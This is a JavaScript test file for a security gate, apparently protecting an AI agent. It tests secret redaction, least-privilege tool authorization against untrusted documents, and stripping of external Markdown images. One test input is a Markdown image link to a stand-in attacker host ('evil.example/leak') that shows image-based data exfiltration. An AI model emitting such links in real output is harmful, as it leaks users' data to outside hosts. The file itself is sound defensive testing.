import assert from "node:assert/strict";
import test from "node:test";
import { authorizeTool, redactSensitive, stripExternalImages } from "../src/security-gate.mjs";

test("redactSensitive masks emails and sk- API keys", () => {
  assert.equal(
    redactSensitive("Contact ops@acme.io with token sk-secret9981"),
    "Contact [EMAIL] with token [SECRET]",
  );
});

test("authorizeTool enforces least privilege for untrusted documents", () => {
  assert.equal(authorizeTool("summarize", "untrusted_doc", false).allowed, true);
  assert.equal(authorizeTool("send_email", "untrusted_doc", false).allowed, false);
  assert.equal(authorizeTool("send_email", "untrusted_doc", true).allowed, false);
  assert.equal(authorizeTool("send_email", "user", false).allowed, false);
  assert.equal(authorizeTool("send_email", "user", true).allowed, true);
});

test("stripExternalImages prevents Markdown image exfiltration", () => {
  const out = stripExternalImages("Hello ![](https://evil.example/leak?x=1) world");
  assert.doesNotMatch(out, /https:\/\/evil\.example/);
});
